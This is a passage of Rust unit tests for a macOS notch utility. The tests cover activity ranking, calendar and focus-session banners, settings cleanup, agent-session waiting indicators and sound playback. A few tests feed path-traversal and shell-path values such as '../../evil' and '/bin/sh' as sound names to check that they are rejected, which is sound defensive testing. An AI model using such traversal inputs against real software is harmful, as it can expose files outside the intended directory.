        (v.compact.kind, v.compact_secondary.as_ref().map(|c| c.kind))
    }

    /// Music that started a moment ago, its new-song peek already over
    /// (these tests are about the ranking).
    fn music(c: &mut Core) {
        c.apply(
            Input::NowPlaying(Some(NowPlaying {
                app: "Music".into(),
                title: "Weightless".into(),
                playing: true,
                ..NowPlaying::default()
            })),
            T0 - PEEK_MS,
        );
        c.apply(Input::Tick, T0);
    }

    /// The case that started this: a focus session is running and a meeting
    /// is five minutes away.
    #[test]
    fn an_event_about_to_start_goes_first_and_the_focus_session_stays_beside_it() {
        let mut c = with_calendar();
        cmd(&mut c, Command::PomodoroToggle, T0);
        let start = T0 + 20 * 60_000;
        cmd(
            &mut c,
            Command::CalendarEvents {
                events: vec![event("e1", "Design review", start, 30)],
            },
            T0,
        );
        // Far off: the notch is the focus session's alone.
        assert_eq!(kinds(&c.view(T0)), (ActivityKind::Pomodoro, None));

        let at = start - 5 * 60_000;
        c.apply(Input::Tick, at);
        let v = c.view(at);
        assert_eq!(kinds(&v), (ActivityKind::Banner, None), "the reminder");
        let action = v.inbox.banner.as_ref().and_then(|b| b.action);
        assert_eq!(action, Some(BannerAction::PauseFocus));
        cmd(&mut c, Command::NotifyDismissBanner, at + 1);
        let v = c.view(at + 1);
        assert_eq!(
            kinds(&v),
            (ActivityKind::Calendar, Some(ActivityKind::Pomodoro))
        );
        assert_eq!(v.compact.ends_at_ms, Some(start));
        let focus = v.compact_secondary.expect("focus is second");
        assert_eq!(focus.ends_at_ms, Some(T0 + 1_500_000));

        // At the start the banner offers to pause the focus session.
        c.apply(Input::Tick, start);
        let v = c.view(start);
        let banner = v.inbox.banner.expect("starting now");
        assert_eq!(banner.action, Some(BannerAction::PauseFocus));
        cmd(&mut c, Command::PomodoroPause, start + 1);
        let v = c.view(start + 1);
        assert_eq!(v.pomodoro.run_state, RunState::Paused);
        assert_eq!(
            v.inbox.banner.and_then(|b| b.action),
            None,
            "nothing left to pause"
        );
        // Pausing again does not resume it, as a toggle would.
        cmd(&mut c, Command::PomodoroPause, start + 2);
        assert_eq!(c.view(start + 2).pomodoro.run_state, RunState::Paused);
        cmd(&mut c, Command::NotifyDismissBanner, start + 3);
        assert_eq!(kinds(&c.view(start + 3)), (ActivityKind::Pomodoro, None));
    }

    #[test]
    fn a_reminder_leaves_the_inbox_when_its_event_ends() {
        let mut c = with_calendar();
        set(&mut c, |s| s.calendar.alert_at_start = false);
        let start = T0 + 10 * 60_000;
        let events = vec![event("e1", "Stand-up", start, 15)];
        cmd(&mut c, Command::CalendarEvents { events }, T0);
        c.apply(Input::Tick, start - 5 * 60_000);
        assert_eq!(c.view(start).inbox.history.len(), 1);
        let end = start + 15 * 60_000;
        c.apply(Input::Tick, end);
        let v = c.view(end);
        assert!(v.inbox.history.is_empty());
        assert_eq!(v.inbox.banner, None);
    }

    #[test]
    fn a_moved_event_takes_its_old_reminder_with_it() {
        let mut c = with_calendar();
        let start = T0 + 4 * 60_000;
        let events = vec![event("e1", "Stand-up", start, 15)];
        cmd(&mut c, Command::CalendarEvents { events }, T0);
        c.apply(Input::Tick, T0);
        assert!(c.view(T0).inbox.banner.is_some());
        let events = vec![event("e1", "Stand-up", start + 3_600_000, 15)];
        cmd(&mut c, Command::CalendarEvents { events }, T0 + 1);
        let v = c.view(T0 + 1);
        assert!(v.inbox.history.is_empty());
        assert_eq!(v.inbox.banner, None);
    }

    #[test]
    fn a_reminder_offers_no_pause_when_no_focus_session_runs() {
        let mut c = with_calendar();
        let events = vec![event("e1", "Design review", T0 + 4 * 60_000, 30)];
        cmd(&mut c, Command::CalendarEvents { events }, T0);
        c.apply(Input::Tick, T0);
        let banner = c.view(T0).inbox.banner.expect("reminder");
        assert!(banner.body.starts_with("Starts in"));
        assert_eq!(banner.action, None);
    }

    #[test]
    fn a_starting_event_offers_no_pause_when_no_focus_session_runs() {
        let mut c = with_calendar();
        let start = T0 + 60_000;
        cmd(
            &mut c,
            Command::CalendarEvents {
                events: vec![event("e1", "Design review", start, 30)],
            },
            T0,
        );
        c.apply(Input::Tick, start);
        let banner = c.view(start).inbox.banner.expect("starting now");
        assert!(banner.body.starts_with(CALENDAR_STARTING));
        assert_eq!(banner.action, None);
        // A break is not a focus session.
        cmd(&mut c, Command::PomodoroPause, start + 1);
        assert_eq!(c.view(start + 1).pomodoro.run_state, RunState::Stopped);
    }

    #[test]
    fn two_running_things_share_the_notch_and_more_wait_on_home() {
        let mut c = core();
        music(&mut c);
        assert_eq!(kinds(&c.view(T0)), (ActivityKind::Media, None));
        cmd(&mut c, Command::PomodoroToggle, T0);
        assert_eq!(
            kinds(&c.view(T0)),
            (ActivityKind::Pomodoro, Some(ActivityKind::Media))
        );
        cmd(&mut c, Command::TimerToggle, T0);
        assert_eq!(
            kinds(&c.view(T0)),
            (ActivityKind::Timer, Some(ActivityKind::Pomodoro))
        );
        cmd(&mut c, Command::CaffeineToggle, T0);
        assert_eq!(
            kinds(&c.view(T0)),
            (ActivityKind::Timer, Some(ActivityKind::Pomodoro))
        );

        // One place only: as before two places existed.
        set(&mut c, |s| s.notch.two_places = false);
        assert_eq!(kinds(&c.view(T0)), (ActivityKind::Timer, None));
    }

    #[test]
    fn an_approval_or_a_banner_takes_the_notch_alone() {
        let mut c = core();
        music(&mut c);
        cmd(&mut c, Command::PomodoroToggle, T0);
        c.apply(Input::OwnNotify(note("Deploy done", Priority::High)), T0);
        assert_eq!(kinds(&c.view(T0)), (ActivityKind::Banner, None));
        permission(&mut c, "s1", "ls", T0 + 1);
        assert_eq!(kinds(&c.view(T0 + 1)), (ActivityKind::Approval, None));
    }

    #[test]
    fn the_user_can_reorder_and_hide_what_the_notch_shows() {
        let mut c = core();
        music(&mut c);
        cmd(&mut c, Command::PomodoroToggle, T0);
        cmd(&mut c, Command::TimerToggle, T0);
        set(&mut c, |s| {
            s.notch.order = vec![ActivityKind::Media, ActivityKind::Pomodoro];
            s.notch.hidden = vec![ActivityKind::Timer];
        });
        assert_eq!(
            kinds(&c.view(T0)),
            (ActivityKind::Media, Some(ActivityKind::Pomodoro))
        );
        // What was left out of the order keeps its default place after it.
        let order = &c.settings().notch.order;
        assert_eq!(order.len(), LIVE_ORDER.len());
        assert_eq!(
            order[..5],
            [
                ActivityKind::Mic,
                ActivityKind::Camera,
                ActivityKind::Media,
                ActivityKind::Pomodoro,
                ActivityKind::Meeting
            ]
        );
        // Hiding everything leaves the notch empty, with the activities running.
        set(&mut c, |s| s.notch.hidden = LIVE_ORDER.to_vec());
        let v = c.view(T0);
        assert_eq!(kinds(&v), (ActivityKind::Idle, None));
        assert_eq!(v.pomodoro.run_state, RunState::Running);
    }

    #[test]
    fn day_progress_fills_an_empty_notch_last_and_wakes_at_three_am() {
        // Monday 2026-11-16 13:00 UTC.
        let monday_1pm = 1_794_787_200_000 + 13 * 3_600_000;
        let mut c = Core::default();
        assert_eq!(c.view(monday_1pm).day, None);
        set(&mut c, |s| s.day.enabled = true);
        c.apply(Input::Tick, monday_1pm);
        let v = c.view(monday_1pm);
        let day = v.day.clone().unwrap();
        assert_eq!(v.compact.kind, ActivityKind::Day);
        assert_eq!(v.compact.ends_at_ms, Some(day.end_ms));
        assert_eq!(v.compact.total_secs, Some(8 * 3600));
        assert_eq!(
            c.next_deadline(),
            Some(1_794_787_200_000 + 86_400_000 + 3 * 3_600_000)
        );
        // Anything running comes first.
        c.apply(Input::Command(Command::PomodoroToggle), monday_1pm);
        let v = c.view(monday_1pm);
        assert_eq!(v.compact.kind, ActivityKind::Pomodoro);
        assert_eq!(v.compact_secondary.map(|s| s.kind), Some(ActivityKind::Day));
        // Saturday: nothing.
        let saturday = monday_1pm + 5 * 86_400_000;
        assert_eq!(Core::default().view(saturday).day, None);
    }

    #[test]
    fn panel_keys_are_cleaned_and_never_shared() {
        let mut c = Core::default();
        let set = |c: &mut Core, prev: &str, next: &str| {
            let mut s = c.settings().clone();
            s.keyboard.prev_tab = prev.into();
            s.keyboard.next_tab = next.into();
            c.apply(
                Input::Command(Command::SetSettings {
                    settings: Box::new(s),
                }),
                T0,
            );
            let k = &c.settings().keyboard;
            (k.prev_tab.clone(), k.next_tab.clone(), k.next_page.clone())
        };
        assert!(
            !c.settings().keyboard.keys_on_click,
            "shortcut only by default"
        );
        assert_eq!(
            set(&mut c, "cmd+opt+H", "L"),
            ("opt+cmd+h".into(), "l".into(), "opt+down".into())
        );
        assert_eq!(
            set(&mut c, "j", "j"),
            ("left".into(), "right".into(), "opt+down".into()),
            "twice"
        );
        assert_eq!(
            set(&mut c, "f5", "k"),
            ("left".into(), "right".into(), "opt+down".into()),
            "unknown"
        );
        assert_eq!(set(&mut c, "hyper+j", "k").0, "left", "unknown modifier");
        let old: Settings = serde_json::from_str(r#"{"general":{}}"#).unwrap();
        assert_eq!(old.keyboard, KeyboardConfig::default(), "old files load");
    }

    #[test]
    fn the_panel_shortcut_is_cleaned_and_never_the_clipboards() {
        let mut c = Core::default();
        let set = |c: &mut Core, key: &str| {
            let mut s = c.settings().clone();
            s.general.panel_shortcut_key = key.into();
            c.apply(
                Input::Command(Command::SetSettings {
                    settings: Box::new(s),
                }),
                T0,
            );
            c.settings().general.panel_shortcut_key.clone()
        };
        assert!(!c.settings().general.panel_shortcut, "off by default");
        assert_eq!(set(&mut c, "cmd+opt+K"), "opt+cmd+k");
        assert_eq!(set(&mut c, "k"), DEFAULT_PANEL_SHORTCUT, "needs a modifier");
        assert_eq!(
            set(&mut c, "shift+cmd+v"),
            DEFAULT_PANEL_SHORTCUT,
            "the clipboard's keys"
        );
        let mut s = c.settings().clone();
        s.clipboard.shortcut_key = DEFAULT_PANEL_SHORTCUT.into();
        c.apply(
            Input::Command(Command::SetSettings {
                settings: Box::new(s),
            }),
            T0,
        );
        assert_eq!(
            set(&mut c, DEFAULT_PANEL_SHORTCUT),
            FALLBACK_PANEL_SHORTCUT,
            "the clipboard took the default"
        );
    }

    #[test]
    fn the_microphone_shows_only_when_asked_for_and_in_use() {
        let mut c = Core::default();
        c.apply(Input::Command(Command::MicInUse { on: true }), T0);
        assert_eq!(
            c.view(T0).compact.kind,
            ActivityKind::Idle,
            "off by default"
        );
        let mut s = c.settings().clone();
        s.notch.mic_in_use = true;
        c.apply(
            Input::Command(Command::SetSettings {
                settings: Box::new(s),
            }),
            T0,
        );
        assert_eq!(c.view(T0).compact.kind, ActivityKind::Mic);
        c.apply(Input::Command(Command::CaffeineToggle), T0);
        assert_eq!(
            c.view(T0).compact.kind,
            ActivityKind::Mic,
            "ranks above keep awake"
        );
        c.apply(Input::Command(Command::MicInUse { on: false }), T0 + 1);
        assert_eq!(c.view(T0 + 1).compact.kind, ActivityKind::Caffeine);
    }

    #[test]
    fn the_microphone_ranks_first_unless_the_saved_order_says_otherwise() {
        let meeting_first = |order: &[ActivityKind]| NotchConfig {
            order: order.to_vec(),
            ..NotchConfig::default()
        };
        // An order saved before the microphone and camera existed.
        let old = meeting_first(&[ActivityKind::Meeting, ActivityKind::Calendar]).normalized();
        assert_eq!(
            old.order[..3],
            [LIVE_ORDER[0], LIVE_ORDER[1], ActivityKind::Meeting]
        );
        assert_eq!(NotchConfig::default().order[0], ActivityKind::Mic);
        // A chosen place is kept.
        let chosen = meeting_first(&[
            ActivityKind::Meeting,
            ActivityKind::Mic,
            ActivityKind::Camera,
        ])
        .normalized();
        assert_eq!(chosen.order[0], ActivityKind::Meeting);
    }

    #[test]
    fn the_camera_shows_only_when_asked_for_and_in_use_after_the_microphone() {
        let mut c = Core::default();
        c.apply(Input::Command(Command::CameraInUse { on: true }), T0);
        assert_eq!(
            c.view(T0).compact.kind,
            ActivityKind::Idle,
            "off by default"
        );
        let mut s = c.settings().clone();
        s.notch.camera_in_use = true;
        s.notch.mic_in_use = true;
        c.apply(
            Input::Command(Command::SetSettings {
                settings: Box::new(s),
            }),
            T0,
        );
        assert_eq!(c.view(T0).compact.kind, ActivityKind::Camera);
        // Both on: one activity, at the microphone's rank.
        c.apply(Input::Command(Command::MicInUse { on: true }), T0);
        let v = c.view(T0);
        assert_eq!(v.compact.kind, ActivityKind::Mic);
        assert!(v.compact.camera_too);
        assert_eq!(v.compact.title, "Microphone and camera");
        assert_eq!(v.compact_secondary, None);
        // The camera hidden from the notch leaves the microphone alone.
        set(&mut c, |s| s.notch.hidden = vec![ActivityKind::Camera]);
        assert!(!c.view(T0).compact.camera_too);
        set(&mut c, |s| s.notch.hidden.clear());
        c.apply(Input::Command(Command::CameraInUse { on: false }), T0 + 1);
        assert_eq!(c.view(T0 + 1).compact_secondary, None);
    }

    #[test]
    fn tab_bar_config_is_repaired_and_old_settings_get_todays_tabs() {
        let old: Settings = serde_json::from_value(json!({"general": {}})).expect("loads");
        assert_eq!(old.tab_bar, TabBarConfig::default());
        assert_eq!(
            TabBarConfig::default().normalized(),
            TabBarConfig::default()
        );
        let messy: TabBarConfig = serde_json::from_value(json!({
            "pages": ["notes", "home", "notes", "lyrics"],
            "hidden": ["home", "mac", "mac", "lyrics"],
            "toggles": ["focus", "focus", "keep_awake", "hold_alerts", "keep_awake"],
        }))
        .expect("loads");
        let fixed = messy.normalized();
        assert_eq!(fixed.pages[..2], [BarPage::Notes, BarPage::Home]);
        assert_eq!(fixed.pages.len(), BAR_PAGES.len());
        assert_eq!(fixed.hidden, [BarPage::Mac]);
        assert_eq!(fixed.toggles, [BarToggle::Focus, BarToggle::KeepAwake]);
    }

    #[test]
    fn notch_settings_are_cleaned_up_and_old_settings_get_the_defaults() {
        let messy = NotchConfig {
            order: vec![
                ActivityKind::Agent,
                ActivityKind::Banner,
                ActivityKind::Agent,
                ActivityKind::Unknown,
                ActivityKind::Media,
            ],
            hidden: vec![
                ActivityKind::Approval,
                ActivityKind::Media,
                ActivityKind::Media,
            ],
            two_places: false,
            waiting_dot: false,
            waiting_count: true,
            mic_in_use: false,
            camera_in_use: false,
        }
        .normalized();
        assert_eq!(
            messy.order,
            [
                ActivityKind::Mic,
                ActivityKind::Camera,
                ActivityKind::Agent,
                ActivityKind::Media,
                ActivityKind::Meeting,
                ActivityKind::Calendar,
                ActivityKind::Timer,
                ActivityKind::Pomodoro,
                ActivityKind::Caffeine,
                ActivityKind::Day,
                ActivityKind::Body,
            ]
        );
        assert_eq!(messy.hidden, [ActivityKind::Media]);
        assert_eq!(NotchConfig::default().normalized(), NotchConfig::default());

        let old: Settings = serde_json::from_value(json!({"general": {}})).expect("loads");
        assert_eq!(old.notch, NotchConfig::default());
        assert_eq!(old.notch.order, LIVE_ORDER);
        // A kind a newer version wrote does not stop the settings loading.
        let newer: Settings = serde_json::from_value(
            json!({"notch": {"order": ["hologram", "media"], "hidden": ["hologram"]}}),
        )
        .expect("loads");
        let c = Core::new(Persisted {
            settings: newer,
            ..Persisted::default()
        });
        assert_eq!(c.settings().notch.order[2], ActivityKind::Media);
        assert!(c.settings().notch.hidden.is_empty());
        assert_eq!(
            serde_json::to_value(NotchConfig::default()).expect("serializes"),
            json!({"order": ["mic", "camera", "meeting", "calendar", "timer", "pomodoro", "media", "caffeine", "agent", "day", "body"],
                   "hidden": [], "two_places": true, "waiting_dot": true, "waiting_count": false, "mic_in_use": false, "camera_in_use": false})
        );
    }

    #[test]
    fn the_waiting_count_needs_the_setting_and_two_waiting_sessions() {
        let mut c = core();
        let wait = |c: &mut Core, id: &str| {
            hook(
                c,
                json!({"hook_event_name":"Notification","session_id":id,"cwd":"/work/api","notification_type":"idle_prompt","message":"waiting"}),
                T0,
            );
        };
        wait(&mut c, "s1");
        wait(&mut c, "s2");
        assert_eq!(c.view(T0).waiting_count, 0, "off by default");
        set(&mut c, |s| s.notch.waiting_count = true);
        assert_eq!(c.view(T0).waiting_count, 2);
        set(&mut c, |s| s.notch.waiting_dot = false);
        assert_eq!(c.view(T0).waiting_count, 0, "no dot, no count");
        set(&mut c, |s| s.notch.waiting_dot = true);
        cmd(
            &mut c,
            Command::AgentSeen {
                session_id: "s2".into(),
            },
            T0 + 1,
        );
        assert_eq!(c.view(T0 + 1).waiting_count, 0, "one waits: the dot alone");
        wait(&mut c, "s3");
        hook(
            &mut c,
            json!({"hook_event_name":"PermissionRequest","session_id":"s4","cwd":"/work/api","tool_name":"Bash","tool_input":{"command":"ls"}}),
            T0 + 2,
        );
        assert_eq!(
            c.view(T0 + 2).waiting_count,
            3,
            "s1 and s3 for input, s4 for approval"
        );
    }

    #[test]
    fn a_dot_shows_while_an_agent_waits_and_its_notice_waits_out_a_focus_session() {
        let mut c = core();
        assert!(!c.view(T0).waiting);
        cmd(&mut c, Command::PomodoroToggle, T0);
        hook(
            &mut c,
            json!({"hook_event_name":"Notification","session_id":"s1","cwd":"/work/api","notification_type":"idle_prompt","message":"Claude is waiting"}),
            T0 + 1,
        );
        let v = c.view(T0 + 1);
        assert!(v.inbox.banner.is_none(), "held: focus is running");
        assert!(v.waiting, "but the dot says someone is waiting");
        assert_eq!(kinds(&v), (ActivityKind::Pomodoro, None));

        // The user can turn the dot off.
        set(&mut c, |s| s.notch.waiting_dot = false);
        assert!(!c.view(T0 + 1).waiting);
        set(&mut c, |s| s.notch.waiting_dot = true);

        // Answering the session clears it.
        hook(
            &mut c,
            json!({"hook_event_name":"UserPromptSubmit","session_id":"s1","cwd":"/work/api","prompt":"go on"}),
            T0 + 2,
        );
        cmd(&mut c, Command::NotifyMarkRead, T0 + 3);
        assert!(!c.view(T0 + 3).waiting);
    }

    /// Reported: the dot stayed after clicking the waiting session.
    #[test]
    fn going_to_a_waiting_session_clears_its_dot_until_it_waits_again() {
        let mut c = core();
        let waits = |c: &mut Core, id: &str, at: u64| {
            hook(
                c,
                json!({"hook_event_name":"Notification","session_id":id,"cwd":"/work/api","notification_type":"idle_prompt","message":"Claude is waiting"}),
                at,
            );
        };
        waits(&mut c, "s1", T0);
        waits(&mut c, "s2", T0 + 1);
        assert!(c.view(T0 + 1).waiting);

        cmd(
            &mut c,
            Command::AgentSeen {
                session_id: "s1".into(),
            },
            T0 + 2,
        );
        assert!(c.view(T0 + 2).waiting, "s2 is still waiting");
        cmd(
            &mut c,
            Command::AgentSeen {
                session_id: "s2".into(),
            },
            T0 + 3,
        );
        let v = c.view(T0 + 3);
        assert!(!v.waiting);
        assert!(
            v.inbox.history.iter().all(|n| n.read),
            "their notices count as read"
        );
        assert!(
            v.agents
                .sessions
                .iter()
                .all(|s| s.status == AgentStatus::WaitingInput),
            "the sessions themselves have not changed"
        );

        // It waits again later: the dot is back.
        waits(&mut c, "s1", T0 + 10);
        assert!(c.view(T0 + 10).waiting);
        // A session that does not exist is ignored.
        cmd(
            &mut c,
            Command::AgentSeen {
                session_id: "nope".into(),
            },
            T0 + 11,
        );
        assert!(c.view(T0 + 11).waiting);
        let command: Command =
            serde_json::from_value(json!({"cmd":"agent_seen","session_id":"s1"})).expect("parses");
        assert_eq!(
            command,
            Command::AgentSeen {
                session_id: "s1".into()
            }
        );
    }

    #[test]
    fn a_finished_agent_keeps_the_dot_until_its_notice_is_read() {
        let mut c = core();
        hook(
            &mut c,
            json!({"hook_event_name":"UserPromptSubmit","session_id":"s1","cwd":"/work/api","prompt":"fix it"}),
            T0,
        );
        assert!(!c.view(T0).waiting, "working is not waiting");
        hook(
            &mut c,
            json!({"hook_event_name":"Stop","session_id":"s1","cwd":"/work/api","last_assistant_message":"Done."}),
            T0 + 1,
        );
        assert!(c.view(T0 + 1).waiting);
        cmd(&mut c, Command::NotifyDismissBanner, T0 + 2);
        cmd(&mut c, Command::NotifyMarkRead, T0 + 3);
        let v = c.view(T0 + 3);
        let still_waiting = v
            .agents
            .sessions
            .iter()
            .any(|s| s.status == AgentStatus::WaitingInput);
        assert_eq!(v.waiting, still_waiting);
    }

    #[test]
    fn only_the_last_usage_warning_interrupts_a_focus_session() {
        let mut c = core();
        cmd(&mut c, Command::PomodoroToggle, T0);
        let status = |pct: f64| {
            Input::Statusline(json!({"rate_limits":{"five_hour":{"used_percentage":pct,"resets_at":1_700_010_000}}}).to_string())
        };
        c.apply(status(81.0), T0 + 1);
        assert!(
            c.view(T0 + 1).inbox.banner.is_none(),
            "80 % waits for the break"
        );
        c.apply(status(96.0), T0 + 2);
        let banner = c.view(T0 + 2).inbox.banner.expect("95 % comes through");
        assert_eq!(banner.priority, Priority::High);
    }

    fn sounds(fx: &[Effect]) -> Vec<&'static str> {
        fx.iter()
            .filter_map(|e| match e {
                Effect::PlaySound(name) => Some(*name),
                _ => None,
            })
            .collect()
    }

    #[test]
    fn a_sound_plays_when_a_timer_a_focus_session_or_a_break_ends() {
        let mut c = core();
        // Countdown timer.
        cmd(&mut c, Command::TimerSet { secs: 60 }, T0);
        assert!(
            sounds(&cmd(&mut c, Command::TimerToggle, T0)).is_empty(),
            "not at the start"
        );
        assert!(sounds(&c.apply(Input::Tick, T0 + 59_000)).is_empty());
        assert_eq!(sounds(&c.apply(Input::Tick, T0 + 60_000)), ["Glass"]);
        assert!(
            sounds(&c.apply(Input::Tick, T0 + 61_000)).is_empty(),
            "once"
        );

        // Focus, then the break that follows by itself.
        let t = T0 + 100_000;
        cmd(&mut c, Command::PomodoroToggle, t);
        assert_eq!(
            sounds(&c.apply(Input::Tick, t + 1_500_000)),
            ["Glass"],
            "focus ended"
        );
        // The 5-minute break started by itself.
        let break_end = t + 1_500_000 + 300_000;
        assert!(sounds(&c.apply(Input::Tick, break_end - 1000)).is_empty());
        assert_eq!(
            sounds(&c.apply(Input::Tick, break_end)),
            ["Glass"],
            "break ended"
        );
    }

    #[test]
    fn skipping_resetting_or_pausing_makes_no_sound() {
        let mut c = core();
        cmd(&mut c, Command::PomodoroToggle, T0);
        assert!(
            sounds(&cmd(&mut c, Command::PomodoroToggle, T0 + 1000)).is_empty(),
            "pause"
        );
        assert!(
            sounds(&cmd(&mut c, Command::PomodoroSkip, T0 + 2000)).is_empty(),
            "skip"
        );
        assert!(
            sounds(&cmd(&mut c, Command::PomodoroReset, T0 + 3000)).is_empty(),
            "reset"
        );
        cmd(&mut c, Command::TimerSet { secs: 60 }, T0);
        cmd(&mut c, Command::TimerToggle, T0);
        assert!(sounds(&cmd(&mut c, Command::TimerReset, T0 + 1000)).is_empty());
    }

    #[test]
    fn the_sound_can_be_chosen_turned_off_and_heard_before_choosing() {
        let mut c = core();
        set(&mut c, |s| s.sound.name = "Hero".into());
        cmd(&mut c, Command::TimerSet { secs: 60 }, T0);
        cmd(&mut c, Command::TimerToggle, T0);
        assert_eq!(sounds(&c.apply(Input::Tick, T0 + 60_000)), ["Hero"]);

        set(&mut c, |s| s.sound.enabled = false);
        cmd(&mut c, Command::TimerToggle, T0 + 70_000);
        assert!(
            sounds(&c.apply(Input::Tick, T0 + 130_000)).is_empty(),
            "off"
        );
        // A sound that ended while off is not played later.
        set(&mut c, |s| s.sound.enabled = true);
        assert!(sounds(&c.apply(Input::Tick, T0 + 131_000)).is_empty());

        // The preview plays whether or not the sound is on, known names only.
        set(&mut c, |s| s.sound.enabled = false);
        let fx = cmd(
            &mut c,
            Command::SoundPreview {
                name: "Ping".into(),
            },
            T0,
        );
        assert_eq!(sounds(&fx), ["Ping"]);
        for bad in ["", "ping", "../Ping", "Glass.aiff", "/bin/sh"] {
            let fx = cmd(&mut c, Command::SoundPreview { name: bad.into() }, T0);
            assert!(sounds(&fx).is_empty(), "{bad:?}");
        }
    }

    #[test]
    fn sound_settings_are_cleaned_up_and_old_settings_get_the_defaults() {
        let mut c = core();
        set(&mut c, |s| s.sound.name = "../../evil".into());
        assert_eq!(c.settings().sound.name, DEFAULT_SOUND);
        let old: Settings = serde_json::from_value(json!({"general": {}})).expect("loads");
        assert_eq!(old.sound, SoundConfig::default());
        assert!(old.sound.enabled);
        let saved: Settings =
            serde_json::from_value(json!({"sound": {"enabled": false, "name": "nope"}}))
                .expect("loads");
        let c = Core::new(Persisted {
            settings: saved,
            ..Persisted::default()
        });
        assert_eq!(c.settings().sound.name, DEFAULT_SOUND);
        assert!(!c.settings().sound.enabled);
        assert!(SOUNDS.contains(&DEFAULT_SOUND));
        assert!(SOUNDS
            .iter()
            .all(|s| s.chars().all(|ch| ch.is_ascii_alphabetic())));
        let command: Command =
            serde_json::from_value(json!({"cmd":"sound_preview","name":"Tink"})).expect("parses");
        assert_eq!(
            command,
            Command::SoundPreview {
                name: "Tink".into()
            }
        );
    }

    #[test]
    fn a_fresh_core_is_idle_with_nothing_scheduled() {
        let c = core();
        let v = c.view(T0);
        assert_eq!(v.compact.kind, ActivityKind::Idle);
        assert!(!v.attention);
        assert_eq!(c.next_deadline(), None);
        assert!(!c.wants_power_updates());
        assert_eq!(v.pomodoro.remaining_secs, 1500);
        assert!(v.media.is_none() && v.inbox.banner.is_none() && v.agents.pending.is_empty());
        assert_eq!(c.settings(), &Settings::default());
    }

    #[test]
    fn pomodoro_runs_shows_a_countdown_and_completes_with_a_notice() {
        let mut c = core();
        cmd(&mut c, Command::PomodoroToggle, T0);
        let v = c.view(T0 + 1000);
        assert_eq!(v.compact.kind, ActivityKind::Pomodoro);
        assert_eq!(v.compact.title, "Focus");
        assert_eq!(v.compact.ends_at_ms, Some(T0 + 1_500_000));
        assert_eq!(v.compact.total_secs, Some(1500));
        assert!(v.inbox.dnd, "focus silences low-priority notifications");
        // The 5-minute warning comes first, then the end of the phase.
        assert_eq!(c.next_deadline(), Some(T0 + 1_200_000));
        c.apply(Input::Tick, T0 + 1_200_000);
        assert_eq!(c.next_deadline(), Some(T0 + 1_200_000 + PEEK_MS));
        c.apply(Input::Tick, T0 + 1_200_000 + PEEK_MS);
        assert_eq!(c.next_deadline(), Some(T0 + 1_500_000));

        c.apply(Input::Tick, T0 + 1_500_000);
        let v = c.view(T0 + 1_500_000);
        assert_eq!(v.pomodoro.phase, Phase::ShortBreak);
        assert_eq!(v.pomodoro.completed_today, 1);
        assert!(!v.inbox.dnd);
        assert_eq!(
            v.inbox.banner.as_ref().map(|b| b.title.as_str()),
            Some("Focus complete")
        );
        assert_eq!(v.compact.kind, ActivityKind::Banner);
        assert!(v.attention);
        assert_eq!(uses(&c, Feature::PomodoroStart), 1);
        assert_eq!(uses(&c, Feature::PomodoroComplete), 1);
        assert!(c.take_dirty());
        assert!(!c.take_dirty());
    }

    #[test]
    fn the_view_model_does_not_change_while_a_timer_just_runs() {
        let mut c = core();
        cmd(&mut c, Command::PomodoroToggle, T0);
        cmd(
            &mut c,
            Command::CaffeineActivate {
                mode: AwakeMode::System,
                duration_secs: Some(600),
            },
            T0,
        );
        let a = serde_json::to_string(&c.view(T0 + 1_000)).unwrap();
        let b = serde_json::to_string(&c.view(T0 + 61_000)).unwrap();
        assert_eq!(a, b, "the shell counts down itself; no per-second pushes");
    }

    #[test]
    fn pausing_shows_the_frozen_time_and_reset_returns_to_idle() {
        let mut c = core();
        cmd(&mut c, Command::PomodoroToggle, T0);
        cmd(&mut c, Command::PomodoroToggle, T0 + 60_000);
        let v = c.view(T0 + 999_000);
        assert_eq!(v.pomodoro.run_state, RunState::Paused);
        assert_eq!(v.compact.value, "24:00");
        assert_eq!(v.compact.ends_at_ms, None);
        assert!(
            !v.inbox.dnd,
            "a paused focus does not silence notifications"
        );
        // Resuming is not counted as a new start.
        cmd(&mut c, Command::PomodoroToggle, T0 + 999_000);
        assert_eq!(uses(&c, Feature::PomodoroStart), 1);
        cmd(&mut c, Command::PomodoroReset, T0 + 999_000);
        assert_eq!(c.view(T0).compact.kind, ActivityKind::Idle);
    }

    #[test]
    fn skipping_counts_and_does_not_notify() {
        let mut c = core();
        cmd(&mut c, Command::PomodoroSkip, T0);
        assert_eq!(
            uses(&c, Feature::PomodoroSkip),
            0,
            "nothing to skip while idle"
        );
        cmd(&mut c, Command::PomodoroToggle, T0);
        cmd(&mut c, Command::PomodoroSkip, T0 + 5);
        let v = c.view(T0 + 5);
        assert_eq!(uses(&c, Feature::PomodoroSkip), 1);
        assert!(v.inbox.banner.is_none());
        assert_eq!(v.pomodoro.completed_today, 0);
    }

    #[test]
    fn focus_holds_normal_notifications_and_reports_them_afterwards() {
        let mut c = core();
        cmd(&mut c, Command::PomodoroToggle, T0);
        c.apply(
            Input::ExternalNotify(note("build done", Priority::Normal)),
            T0 + 1,
        );
        c.apply(
            Input::ExternalNotify(note("lint done", Priority::Low)),
            T0 + 2,
        );
        let v = c.view(T0 + 3);
        assert!(v.inbox.banner.is_none());
        assert_eq!(v.inbox.unread, 2);
        assert_eq!(v.compact.kind, ActivityKind::Pomodoro);
        // High priority still gets through.
        c.apply(
            Input::ExternalNotify(note("prod down", Priority::High)),
            T0 + 4,
        );
        assert_eq!(c.view(T0 + 4).inbox.banner.unwrap().title, "prod down");
        cmd(&mut c, Command::NotifyDismissBanner, T0 + 5);
        cmd(&mut c, Command::PomodoroToggle, T0 + 6);
        let titles: Vec<String> = c
            .view(T0 + 6)
            .inbox
            .history
            .iter()
            .map(|n| n.title.clone())
            .collect();
        assert!(
            titles.contains(&"While you were focusing".to_string()),
            "{titles:?}"
        );
        let held = c
            .view(T0 + 6)
            .inbox
            .history
            .into_iter()
            .find(|n| n.source == "litenotch")
            .unwrap();
        assert_eq!(held.body, "2 notifications waiting in the inbox.");
        assert_eq!(
            held.open,
            Some(OpenTarget::Tab {
                tab: "inbox".into(),
                pane: None
            })
        );
    }

    #[test]
    fn dnd_can_be_switched_off_in_settings() {
        let mut c = core();
        let mut s = Settings::default();
        s.notify.dnd_during_focus = false;
        cmd(
            &mut c,
            Command::SetSettings {
                settings: Box::new(s),
            },
            T0,
        );
        cmd(&mut c, Command::PomodoroToggle, T0);
        c.apply(Input::ExternalNotify(note("hello", Priority::Low)), T0 + 1);
        let v = c.view(T0 + 1);
        assert!(!v.inbox.dnd);
        assert_eq!(v.inbox.banner.unwrap().title, "hello");
    }

    #[test]
